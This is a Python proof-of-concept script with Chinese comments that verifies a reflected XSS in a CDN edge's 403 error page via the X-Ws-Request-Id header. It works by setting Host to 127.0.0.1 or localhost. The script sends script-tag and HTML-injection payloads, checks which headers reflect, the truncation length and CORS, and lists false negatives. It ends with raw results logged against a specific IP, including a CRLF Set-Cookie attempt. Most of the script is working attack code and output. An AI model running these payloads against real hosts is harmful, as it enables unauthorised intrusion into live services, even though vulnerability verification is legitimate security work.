#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CDN/反向代理边缘 403 错页的请求头反射 —— Host 内部名（127.0.0.1 / localhost）专属分支

缺陷：403 模板把请求头 X-Ws-Request-Id 原文插进 HTML 文本上下文（`<br>Request-Id: <值>`）
      以及响应头 `x-ws-request-id`，不做 HTML 实体化 ⇒ 注入 `"><script>...</script>`
      即在同源错页执行脚本。
同一模板的 URL 行 / <pre> 块对 URL 与 Host 已正确实体化（&quot; &gt; &lt;），构成同页内
决定性对照 —— 证明不是"整页不转义"，而是该字段单独漏编码。

与 400 错页模板（任意路径触发，见 kb#cdn-edge-400-errorpage-x-ws-request-id-header-reflection）的区别：
  · 本模板仅在 Host 为 127.0.0.1 / localhost（含 :port 变体）时进入；
  · Host 为业务域名时不进 403 模板：80 回 301/162B，443 回 404/552B 或 200 站点页。

用法:
  python3 cdn_edge_403_host_localhost_reflect.py <edge_ip> [port=80] [business_vhost]
  python3 cdn_edge_403_host_localhost_reflect.py 146.103.79.17 80 site.example.cc
"""
import socket
import ssl
import sys
import re

MARK = "qapwn403a"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def conn(ip, port, tls, sni=None, timeout=8):
    s = socket.create_connection((ip, port), timeout=timeout)
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=sni or ip)
    return s


def send(ip, port, tls, req_bytes, sni=None, timeout=8):
    s = conn(ip, port, tls, sni, timeout)
    s.sendall(req_bytes)
    buf = b""
    while True:
        try:
            chunk = s.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    s.close()
    return buf


def get(ip, port, tls, host_hdr, path="/", extra=(), sni=None):
    head = [f"GET {path} HTTP/1.1", f"Host: {host_hdr}", f"User-Agent: {UA}"]
    head += list(extra)
    head += ["Connection: close", "", ""]
    return send(ip, port, tls, "\r\n".join(head).encode(), sni)


def split(resp):
    h, _, b = resp.partition(b"\r\n\r\n")
    return h.decode("latin-1", "replace"), b.decode("utf-8", "replace")


def status(h):
    return h.splitlines()[0].strip() if h else "(no response)"


def main():
    ip = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    vhost = sys.argv[3] if len(sys.argv) > 3 else "site.example.cc"
    tls = port in (443, 8443)
    print(f"### 目标 {ip}:{port}   业务 vhost 对照: {vhost}\n")

    # [0] Host 触发矩阵：只有内部名才进该 403 模板
    print("[0] Host 触发矩阵（单变量，仅改 Host）")
    for hh in ("127.0.0.1", "localhost", f"127.0.0.1:{port}", f"localhost:{port}", vhost):
        h, b = split(get(ip, port, tls, hh, "/", sni=vhost))
        has_tpl = ("Request-Id:" in b) and ('class="K"' in b)
        print(f"    Host={hh:<28} -> {status(h):<24} body={len(b.encode()):<7} 403模板={has_tpl}")
    print("    => 判据：内部名 403 + 模板；业务 vhost 不进模板（80 常见 301/162B）\n")

    # [1] 阳性：X-Ws-Request-Id 未编码
    print("[1] 阳性：X-Ws-Request-Id 注入")
    pay = '"><script>alert(1)</script>'
    h2, b2 = split(get(ip, port, tls, "127.0.0.1", "/",
                       extra=[f"X-Ws-Request-Id: {pay}"], sni=vhost))
    hdr_echo = any(l.lower().startswith("x-ws-request-id:") and pay in l
                   for l in h2.splitlines())
    body_echo = f"Request-Id: {pay}" in b2
    raw_tag = "<script>alert(1)</script>" in b2
    print(f"    {status(h2)}  body={len(b2.encode())}B")
    print(f"    响应头原样回显={hdr_echo}  body内Request-Id行原样={body_echo}  裸<script>={raw_tag}")
    print("    => 三项全 True 即成立\n")

    # [2] 上下文：HTML 文本上下文而非属性值
    print("[2] 上下文判定：注入标签是否被当真实标记")
    p2 = f'q{MARK}"><div id="{MARK}">PWNED</div><x y="'
    _, b3 = split(get(ip, port, tls, "127.0.0.1", "/",
                      extra=[f"X-Ws-Request-Id: {p2}"], sni=vhost))
    landed = f'<div id="{MARK}">PWNED</div>' in b3
    print(f"    注入标签原样落地={landed}")
    print("    => True 说明落在文本上下文（\" 不是属性边界）\n")

    # [3] 阴性对照：同模板的 URL/Host 两处已实体化
    print("[3] 阴性对照：同模板 URL / Host 已实体化（证明是该字段单独漏转义）")
    _, b4 = split(get(ip, port, tls, f'127.0.0.1{pay}', "/", sni=vhost))
    enc = ("&quot;&gt;&lt;script&gt;" in b4) and ("<script>" not in b4)
    print(f"    Host 注入 -> body={len(b4.encode())}B 实体化={enc} 裸<script>={'<script>' in b4}")
    _, b5 = split(get(ip, port, tls, "127.0.0.1",
                      "/qa" + MARK + "%22%3E%3Cscript%3Ealert(1)%3C/script%3E", sni=vhost))
    print(f"    路径注入 -> body={len(b5.encode())}B 裸<script>={'<script>' in b5}")
    print("    => 两者均无裸标签 ⇒ 该模板有转义实现，问题定位在 X-Ws-Request-Id 一处\n")

    # [4] 头名唯一性
    print("[4] 头名唯一性（其余 8 个候选头）")
    for name in ("Request-Id", "X-Request-Id", "X-Real-IP", "X-Forwarded-For",
                 "User-Agent", "Referer", "Origin", "Cookie"):
        _, bb = split(get(ip, port, tls, "127.0.0.1", "/",
                          extra=[f"{name}: {MARK}"], sni=vhost))
        print(f"    {name:<16} reflected={MARK in bb}")
    print("    => 只有精确头名 X-Ws-Request-Id 进入该位置\n")

    # [5] 反射长度上限
    print("[5] 反射长度上限（payload 必须短）")
    _, b6 = split(get(ip, port, tls, "127.0.0.1", "/",
                      extra=[f"X-Ws-Request-Id: {'A' * 200}"], sni=vhost))
    m = re.search(r"Request-Id: (A*)", b6)
    print(f"    发送 200 个 A，实际保留 {len(m.group(1)) if m else 0} 个"
          f"（约 87~90 字符截断，跨节点略有差异；≤85 最稳）\n")

    # [6] CORS 预检：浏览器跨站不可伪造该头
    print("[6] CORS 预检（跨站浏览器能否自设该头）")
    opt = "\r\n".join([
        "OPTIONS / HTTP/1.1", "Host: 127.0.0.1",
        "Origin: https://evil.example", "Access-Control-Request-Method: GET",
        "Access-Control-Request-Headers: x-ws-request-id",
        "Connection: close", "", ""]).encode()
    h7, _ = split(send(ip, port, tls, opt, sni=vhost))
    acao = "access-control-allow-origin" in h7.lower()
    print(f"    {status(h7)}  ACAO存在={acao}")
    print("    => 无 Access-Control-Allow-* ⇒ 第三方页面 fetch/XHR 无法自设该头，")
    print("       利用面限定为「能自设请求头的一端」：非浏览器客户端、上游代理/WAF 传递链、")
    print("       同源脚本、或把该头写进请求的 server-side request validation 注入点\n")

    # [7] 稳定性
    print("[7] 稳定性：同 payload 连发 3 次")
    for i in range(3):
        hh, bb = split(get(ip, port, tls, "127.0.0.1", "/",
                           extra=[f"X-Ws-Request-Id: {pay}"], sni=vhost))
        print(f"    #{i + 1} {status(hh)} body={len(bb.encode())}B 裸<script>={'<script>alert(1)</script>' in bb}")

    print("\n### 判据汇总")
    print("  成立 = [1] 三项全 True + [2] True + [3] True + [0] 内部名才进模板")
    print("  上调 high 的条件：出现 access-control-allow-origin 放行，或该 403 页能承载真实运维流量")
    print("  常见假阴性：")
    print("    - 没把 Host 改成 127.0.0.1 / localhost（业务域名根本进不了该模板，80 回 301）")
    print("    - 经过会重写请求头的中间代理（必须 curl --noproxy '*' / 裸 socket）")
    print("    - payload 超 ~87 字符被截断，看起来'没反射'")
    print("    - 头名拼错或大小写变体：只有精确的 X-Ws-Request-Id 生效")
    print("    - 在 443 上把 Host 设成裸 IP：可能命中默认站点 200，而不是 403 模板")


if __name__ == "__main__":
    main()


# =====================================================================
# 实测原始回显（146.103.79.17，2026-11-13 02:47–03:08 UTC）
# =====================================================================
# [基线] GET / Host: 127.0.0.1
#   HTTP/1.1 403 Forbidden / Server: nginx / Content-Length: 1957
#   x-ws-request-id: 6af67a57_PS-000-04mdk148_45249-62975
#   body: <div class="K">403</div> ... IP: 83.141.71.57 ... Node information: PS-000-04mdk148
#         <br>URL: http://127.0.0.1/
#         <br>Request-Id: 6af67a57_PS-000-04mdk148_45249-62975
#         <br>Check: ...
#         <pre class="B G">http://127.0.0.1/</pre>
#
# [触发矩阵·80] 127.0.0.1 / localhost / 127.0.0.1:80 / localhost:80 → 403 / 1957B
#               业务域名、裸 IP → 301 / 162B（Location: https://<业务域名>/）
#               恶意/不可路由 Host（evil.com、169.254.169.254、2130706433、0x7f000001 等）→ RST（curl exit 56）
# [触发矩阵·443] 127.0.0.1 / localhost → HTTP/2 403 / 1959~1950B；业务域名 → 404 / 552B；裸 IP → 200 / 182730B
#
# [阳性] Host: 127.0.0.1 + X-Ws-Request-Id: "><script>alert(1)</script>
#   HTTP/1.1 403 Forbidden / Content-Length: 1948
#   x-ws-request-id: "><script>alert(1)</script>          ← 未编码
#   body: <br>Request-Id: "><script>alert(1)</script>     ← 未编码
#
# [上下文] X-Ws-Request-Id: q"><div id="pwn128847">PWNED</div><x y="
#   → 403 / 1961B，body 原样出现 <div id="pwn128847">PWNED</div>
#   443 同 payload（pwn443）同样原样落地
#
# [同模板阴性对照]
#   Host: 127.0.0.1"><script>alert(1)</script> → 400 / 2491B
#     body: URL: http://127.0.0.1&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;/  裸标签 0
#   路径 /qaRnd128847%22%3E%3Cscript%3Ealert(1)%3C/script%3E → 403 / 2057B
#     URL 行与 <pre> 行均保留 %22%3E%3C 形态，无裸标签
#
# [头名唯一性] Request-Id / X-Request-Id / X-Real-IP / X-Forwarded-For /
#              User-Agent / Referer / Origin / Cookie → grep 全部 0
#
# [反射长度上限] 发送 85 → 反射 85；88 / 90 / 92 / 95 / 100 / 200 → 均截断为 87
#
# [CORS] OPTIONS + Origin: https://evil128847.com + Access-Control-Request-Headers: x-ws-request-id
#   → 403 / 1957B，无任何 access-control-* 头 ⇒ 浏览器跨站不可自设该头
#
# [响应头注入未成立] X-Ws-Request-Id: aaaa%0d%0aSet-Cookie: pwn128847=1
#   → 响应头仍为单行 x-ws-request-id: aaaa%0d%0aSet-Cookie: pwn128847=1（百分号编码原样，未拆行）
#
# [稳定性] 同 payload 3/3 恒 403 / 1948B / 裸 script 在场；跨 PS-000-04mdk148 与 PS-000-04DYL213 两节点复现